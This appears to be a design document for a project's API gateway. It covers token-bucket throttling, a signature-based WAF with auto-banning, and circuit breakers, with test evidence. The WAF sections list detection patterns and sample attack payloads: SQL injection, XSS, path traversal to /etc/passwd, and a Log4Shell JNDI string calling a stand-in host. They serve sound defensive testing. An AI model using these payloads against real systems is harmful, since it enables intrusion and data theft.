# API gateway: WAF, throttling and reliability

Project: **ServiYa**. Component: `backend/api-gateway` (Spring Cloud Gateway, WebFlux).

This document describes three capabilities added to the API gateway, the single entry point
for all browser traffic (`nginx :8443 → gateway :8080 → monolith / notifications-service / chat-service`):

| # | Capability | Quality attribute | Tactic |
|---|---|---|---|
| 1 | **Throttling integrated with the rate limit** | Performance / Availability | *Manage work requests*: limit event response + throttle (shape) + load shedding |
| 2 | **WAF integrated with the API gateway** | Security | *Resist attacks*: detect intrusion, limit access, block repeat offenders |
| 3 | **Circuit breaker + timeout + bounded retry + graceful degradation** | Availability (Reliability) | *Detect faults* (timeout), *Recover* (retry), *Prevent* (circuit breaker), *Degradation* |

All three reuse what the gateway already had: the uniform error body (contract 4.4), the
`redis-coord` instance with the ACL user `svc-gateway-coord`, the shared Resilience4j circuit
breaker for `redis-coord`, and Micrometer/Prometheus metrics.

---

## 1. Where it runs: the gateway filter chain

```
request
  │
  ▼  CorrelationIdWebFilter        HIGHEST_PRECEDENCE      X-Request-Id on request + response
  ▼  WafWebFilter  (NEW)           HIGHEST_PRECEDENCE+10   ban check → method/UA/path/query/headers → body
  ▼  Spring Security               -100                    JWT ES256 + min_iat + route authorization
  ▼  AuthRateLimitWebFilter        -1                      per-IP sliding windows on /api/v1/auth/**
  ▼  GlobalRateLimitWebFilter      0     (EXTENDED)        token bucket api-default → pass / THROTTLE / 429
  ▼  route: CircuitBreaker (NEW) ─► Retry (NEW) ─► NettyRoutingFilter ─► service
                 │ timeout / connection error / breaker OPEN
                 └─► forward:/__fallback/<service> → FallbackController → 503 SERVICE_UNAVAILABLE
```

The WAF runs **first**: an attack is rejected before the gateway spends a JWT validation, a
Redis round trip for the quota or a connection to a backend.

### 1.1 Prerequisite fix: the real client IP (`ClientIpResolver`)

The gateway sits behind the frontend's nginx (Lab 04), so `request.getRemoteAddress()` is the
**nginx container's IP**. Before this change, both rate limit filters keyed anonymous traffic on
that IP, so every anonymous user shared one bucket and one login quota. A per-IP WAF ban would
have banned *everyone*.

`edge/ClientIpResolver` resolves the IP the same way the monolith does with
`forward-headers-strategy=native`:

- `X-Real-IP` / `X-Forwarded-For` are honoured **only** if the immediate hop is in
  `serviya.edge.trusted-proxies` (default: private ranges + loopback). nginx *overwrites*
  `X-Real-IP` with `$remote_addr`, so a client can't spoof it through nginx.
- `X-Forwarded-For` is walked right to left; the first untrusted hop is the client.
- Only IP literals are accepted: never host names (which would trigger DNS) or arbitrary text
  (which would end up inside a Redis key).

Both rate limit filters and the WAF now use it.

---

## 2. Throttling integrated with the rate limit

### 2.1 Design

One token bucket (`api-default`, Lua `ratelimit_token_bucket.lua` in `redis-coord`) drives
**three** zones. The Lua script already returned the remaining tokens; the gateway now uses them.

```
 tokens left ▲
    capacity │  PASS (no delay)
             │
 soft limit  ┤───────────────────────  soft = capacity × soft-limit-ratio (default 25 %)
             │  THROTTLE: delay = max-delay × (1 − remaining / soft)     (linear 0 → max-delay)
          0  ┤───────────────────────
             │  RATE LIMIT: 429 RATE_LIMITED + Retry-After
```

- **Same Redis call**: deciding to throttle costs nothing extra; the decision comes from the
  same atomic script that enforces the limit.
- **Non-blocking delay** (`Mono.delay`): no thread is held while a request waits.
- **Shaping**: a client that is slowed down sends fewer requests per second, which lets its
  bucket refill. A well-behaved sequential client reaches an equilibrium near the refill rate
  and never sees a 429 (see evidence 2.4).
- **Load shedding**: at most `max-concurrent-delayed` requests wait at once per instance. Beyond
  that the request is rejected immediately with 429 (`Retry-After: 1`), so throttling can never
  become an unbounded queue that exhausts memory or connections.
- **Fail-open preserved**: if `redis-coord` is down the bucket state is unknown, so there is
  neither a delay nor a 429 (policy D-07 for `api-default` is OPEN).
- Informational headers: `RateLimit-Limit`, `RateLimit-Remaining`, and `X-Throttle-Delay-Ms`
  when a request was slowed down.

### 2.2 Code

| File | Role |
|---|---|
| `ratelimit/AdaptiveThrottle.java` | delay curve + bounded counter of delayed requests + metrics |
| `ratelimit/GlobalRateLimitWebFilter.java` | pass → throttle → 429, quota headers, real client IP |
| `ratelimit/RateLimitDecision.java` | now carries `remaining` and `limit` from the Lua result |
| `ratelimit/GatewayRateLimitProperties.java` | `serviya.ratelimit.throttle.*` |

### 2.3 Configuration

```yaml
serviya.ratelimit:
  api-default: { capacity: 200, refill-per-second: 5 }
  throttle:
    enabled: true                 # THROTTLE_ENABLED
    soft-limit-ratio: 0.25        # THROTTLE_SOFT_LIMIT_RATIO
    max-delay: 1500ms             # THROTTLE_MAX_DELAY
    max-concurrent-delayed: 200   # THROTTLE_MAX_CONCURRENT_DELAYED
```

Metrics: `gateway_throttle_decision_total{result=delayed|shed}` and the gauge
`gateway_throttle_delayed_inflight`.

### 2.4 Evidence (real Redis 7, ACL user `svc-gateway-coord`, bucket 20, refill 1/s, max-delay 1 s)

26 sequential requests from one client:

| Requests | Status | `RateLimit-Remaining` | `X-Throttle-Delay-Ms` | Latency |
|---|---|---|---|---|
| 1–15 | 200 | 19 → 5 | — | ~15 ms |
| 16 | 200 | 4 | 200 | 0.21 s |
| 17–18 | 200 | 3 | 400 | 0.41 s |
| 19–20 | 200 | 2 | 600 | 0.61 s |
| 21–25 | 200 | 1 | 800 | 0.81 s (equilibrium with the refill) |
| 26 | 200 | 0 | 1000 | 1.01 s |

40 parallel requests from one client (the throttle can't pace a burst that arrives all at once,
so the hard limit applies):

```
20 × 200 OK          (5 of them throttled)
20 × 429 Too Many Requests, Retry-After: 1
```

---

## 3. WAF integrated with the API gateway

### 3.1 Design

`waf/WafWebFilter` is a `WebFilter` inside the gateway. It isn't a separate appliance, so it
shares the gateway's correlation id, error format, real client IP, Redis and metrics. For each
request it runs these steps:

1. **IP ban check**: a repeat offender gets 403 `WAF_BLOCKED` with `Retry-After`, even for a clean request.
2. **Request head** (cheap, no body read):
   - method allowlist (`TRACE`, `CONNECT`, … blocked);
   - scanner `User-Agent`s (sqlmap, nikto, nmap, nuclei, …);
   - signatures in the **path**, **each query parameter** and **header values** (`Authorization`
     and `Cookie` are skipped).
3. **Body** (only JSON / form-urlencoded / text; **multipart uploads are never read**):
   - size limit (413 `PAYLOAD_TOO_LARGE`);
   - JSON is parsed, and string values and field names are inspected, **skipping password fields**.
   - The body is read once and replayed intact to the backend.
4. **Auto-ban**: in `BLOCK` mode each block is a *strike*. `strikes` strikes within `window` ban
   the IP for `duration`, for every route.

Normalisation before matching: `%XX` decoding applied **twice** (catches double encoding),
`+` → space in query/form, and SQL comments `/**/` → space (catches `union/**/select`).

**Modes**: `BLOCK` (403) or `DETECT` (log + metric only, never bans). Use DETECT to tune false
positives on real traffic before enforcing.

### 3.2 Rule set (`WafInspector.DEFAULT_RULES`)

Rule ids follow the OWASP Core Rule Set families so logs read the same way.

| Id | Category | Applies to | Detects |
|---|---|---|---|
| 942100–942150 | SQL injection | path, query, headers, body | `union select`, tautologies `' or 1=1`, stacked `; drop table`, `admin'--`, `sleep()`/`benchmark()`, `information_schema` |
| 941100–941140 | XSS | path, query, headers, body | `<script`, `on*=` handlers inside tags, `javascript:fn(`, `<iframe/svg/object…`, `document.cookie`, `eval(` |
| 930100–930110 | Path traversal / LFI | path, query, headers | `../`, `..\`, `/etc/passwd`, `win.ini`, `/proc/self/` |
| 930130 | Sensitive paths | path | `/.env`, `/.git`, `/wp-admin`, `/phpmyadmin`, `*.php`, `*.sql`, `*.bak` |
| 932100–932110 | Command injection | path, query | `; cat`, `\| whoami`, `$(…)`, backticks |
| 944100–944110 | Java / Log4Shell | all | `${jndi:`, `${lower:`, `java.lang.Runtime` |
| 920100 | Protocol | path, query, headers | NUL byte, CR/LF (response splitting) |
| 920200 / 920300 | Protocol | — | disallowed method / body too large |
| 913100 | Scanner | `User-Agent` | known vulnerability scanners |

**Avoiding false positives** in a marketplace with free text (chat, descriptions, reviews):

- Command injection and traversal are **not** checked in bodies: "hola; cat lovers" and
  "espera.../" are legitimate chat messages.
- The query is inspected **per parameter**, so the `&` separator never looks like "`& command`".
- Header rules exclude command injection: the `;` in `User-Agent` and the `&` in `Referer` are normal.
- Password fields (`password`, `newPassword`, …) are not inspected: a password may legitimately be `' OR '1'='1'--`.

**ReDoS safety**: every quantifier is bounded (`\s{0,10}`, `[^>]{0,200}`). A test evaluates a
500 KB hostile input in well under the 2 s budget.

### 3.3 Auto-ban state in `redis-coord`

| Key | Type | TTL | Written by |
|---|---|---|---|
| `rl:v1:{ip:<addr>}:waf-strikes` | ZSET | `window` | `waf_strike.lua` (ZREMRANGEBYSCORE / ZADD / ZCARD / PEXPIRE) |
| `rl:v1:{ip:<addr>}:waf-ban` | HASH `until` | `duration` | `waf_strike.lua` (HSET / PEXPIRE); read by `waf_ban_check.lua` (HMGET / TIME) |

- Both keys share the hash tag `{ip:<addr>}` (cluster-safe) and live under `rl:*`. They use
  only commands the existing `svc-gateway-coord` ACL grants, so **the ACL is unchanged**.
  This was verified against Redis 7 with that exact ACL line; a key outside `rl:*` gets `NOPERM`.
- The state is shared by every gateway instance, so a ban survives the Lab 06 failover
  (active → warm spare).
- **Fail-open**: if Redis is down, the ban is neither checked nor recorded, but signature
  blocking continues. It needs no Redis.
- The ban check is a script, not a direct `HMGET`. Spring Data Redis's reactive `HMGET` fails to
  deserialize the `nil` of a missing key. That error would also trip the **shared** `redis-coord`
  circuit breaker and silently switch the rate limiter and `min_iat` to fail-open. The real-Redis
  end-to-end run caught this; the script also uses Redis's clock, which avoids clock skew.

### 3.4 Configuration

```yaml
serviya.waf:
  enabled: true              # WAF_ENABLED
  mode: BLOCK                # WAF_MODE = BLOCK | DETECT
  inspect-body: true         # WAF_INSPECT_BODY
  max-body-size: 256KB       # WAF_MAX_BODY_SIZE
  auto-ban: { enabled: true, strikes: 5, window: 10m, duration: 15m }   # WAF_AUTO_BAN_*
  # also: excluded-body-fields, blocked-user-agents, allowed-methods, excluded-paths
serviya.edge.trusted-proxies: 10.0.0.0/8,172.16.0.0/12,192.168.0.0/16,127.0.0.0/8,::1/128,fc00::/7
```

Metrics: `gateway_waf_match_total{rule,category,target,action=block|detect}` and
`gateway_waf_ban_total{result=banned|check-error|strike-error}`. Every block is logged as
`WAF BLOCK rule=… category=… target=… ip=… sample="…" requestId=…`. The sample is truncated and
stripped of newlines, which prevents log injection.

### 3.5 Evidence (real gateway jar + Redis 7)

| Request (attacker 198.51.100.66) | Result |
|---|---|
| `GET /api/v1/services?q=1' UNION SELECT password FROM users--` | 403 `WAF_BLOCKED` |
| `POST /api/v1/auth/login` with `<script>` in the JSON | 403 `WAF_BLOCKED` |
| `?file=..%2f..%2fetc%2fpasswd` | 403 `WAF_BLOCKED` |
| header `X-Api-Version: ${jndi:ldap://evil/a}` | 403 `WAF_BLOCKED` |
| `User-Agent: sqlmap/1.8` | 403 `WAF_BLOCKED` (5th strike → banned) |
| **clean** `GET /api/v1/services` from the same IP | 403 `WAF_BLOCKED`, `Retry-After: 900` |
| clean user: `?q=pintura+%26+jardines` | 200 |
| clean user: login with password `' OR '1'='1'--` | 200, body reached the backend byte-for-byte |
| 1.1 MB JSON body | 413 `PAYLOAD_TOO_LARGE` |

---

## 4. Reliability: circuit breaker, timeout, bounded retry, graceful degradation

### 4.1 Problem

Before this change, a hung backend held every request for the full 30 s `response-timeout`, and a
dead backend produced raw 500/504 responses. Nothing stopped the gateway from hammering a service
that was already failing. A failing `notifications-service` also tied up gateway resources that
the monolith's traffic needed.

### 4.2 Design (per HTTP route; the chat WebSocket route is excluded)

```yaml
filters:
  - name: CircuitBreaker            # outermost: sees ONE outcome after retries
    args: { name: monolith, fallbackUri: forward:/__fallback/monolith }
  - *idempotent-retry               # Retry: GET/HEAD only, on IOException only
```

| Mechanism | Setting | Why |
|---|---|---|
| **Time limiter** | monolith 20 s (serves photos/uploads), others 5 s | detect hung services well before the 30 s socket timeout |
| **Circuit breaker** | count window 20, min 10 calls, ≥50 % failures **or** ≥80 % slow calls (>5 s) → OPEN for 10 s; 3 trial calls in HALF_OPEN | fail fast, give the service time to recover, probe before closing |
| **Retry** | 2 retries, exponential backoff 100 → 400 ms; **GET/HEAD only**; **connection errors only** | absorbs a Pod restart or the active → spare failover without duplicating side effects |
| **Graceful degradation** | `FallbackController`: 503 `SERVICE_UNAVAILABLE` + `Retry-After` + correlation id | uniform contract-4.4 body the frontend already shows; no raw 500/504 |
| **Fault isolation** | one breaker per downstream service | a dead `notifications-service` doesn't degrade the monolith or the chat |

Deliberate choices:

- **Business 5xx responses are not failures.** Only transport errors and timeouts count, so a
  service's own 503 (for example the chat's ticket store) passes through unchanged with its own
  code. They are also not retried.
- **POST/PUT/PATCH/DELETE are never retried**, because retrying could duplicate a request or a payment.
- `/__fallback/**` is reachable only through an internal `forward:`. Direct access is denied in
  `GatewaySecurityConfig`.

Metrics: `resilience4j_circuitbreaker_state{name}` (exported automatically) and
`gateway_fallback_total{service,cause=error|timeout|breaker-open}`.

### 4.3 Evidence (real gateway jar; the monolith stub was stopped, then restarted)

| Phase | Result |
|---|---|
| Requests 1–10 with the monolith down | 503 in ~320 ms each (two retries with backoff, then fallback, `cause=error`) |
| Requests 11–14 | 503 in **~8 ms**: breaker OPEN, no connection attempted (`cause=breaker-open`) |
| Monolith back up, immediately | 503 (still OPEN: the service gets its recovery window) |
| After 10 s | HALF_OPEN → trial calls succeed → CLOSED → **200** |

Automated equivalent: `resilience/ApiGatewayResilienceTest` covers a GET retried after a dropped
connection (backend hit twice → 200), a POST never retried (hit once → 503), a 500 passed through
and not retried, a hung service → 503 in < 2.5 s, a dead service opening only its own breaker
while the monolith keeps answering 200, and the fallback being unreachable from outside.

---

## 5. Tests

`./mvnw test` in `backend/api-gateway`: **120 tests, 0 failures** (49 before this change).

| Test class | Covers |
|---|---|
| `ratelimit/AdaptiveThrottleTest` | delay curve, unknown quota, bounded delay slots |
| `ratelimit/GlobalRateLimitWebFilterTest` | pass / throttle / shed / 429, quota headers, real IP behind nginx |
| `edge/ClientIpResolverTest` | trusted vs direct client, XFF walk, non-IP values rejected, CIDR matching |
| `waf/WafInspectorTest` | 18 attack payloads blocked, 11 legitimate requests allowed, JSON/form/malformed bodies, ReDoS bound |
| `waf/WafWebFilterTest` | 403, ban, intact body replay, 413, multipart skipped, DETECT mode, health probe excluded |
| `waf/WafBanStoreTest` | key convention, ban/strike mapping, fail-open |
| `resilience/ApiGatewayResilienceTest` | full Spring context with real HTTP backends (see 4.3) |

---

## 6. Limitations and next steps

- **WebSocket frames are not inspected.** The handshake (`/api/chat/v1/ws`) goes through the WAF,
  but chat messages sent over the socket don't. The chat-service already validates content
  (`ContactInfoDetector`, rate limit); extending the WAF to frames would mean decorating the
  WebSocket session.
- **Signature-based WAF.** It stops common, automated attacks and scanners. It is not a full
  OWASP CRS (no anomaly scoring or paranoia levels). The rules are data (`WafRule`) and can be
  extended. For production, ModSecurity + CRS on the nginx edge would add defence in depth.
- **Trusted proxies default to private ranges.** If the gateway's port 8080 is reachable from a
  private network without going through nginx, a client there could set `X-Real-IP`. In
  production, set `GATEWAY_TRUSTED_PROXIES` to the real proxy addresses.
- **Throttling is per instance** for the delay-slot counter; the bucket itself is global in Redis.
- **Lab 05/06 Kubernetes manifests** keep `RATE_LIMIT_ENABLED=false` (they measure the load
  balancer, not throttling), and `redis-coord` isn't deployed there, so the WAF ban fails open.
  Signature blocking and circuit breakers are active in Kubernetes too.
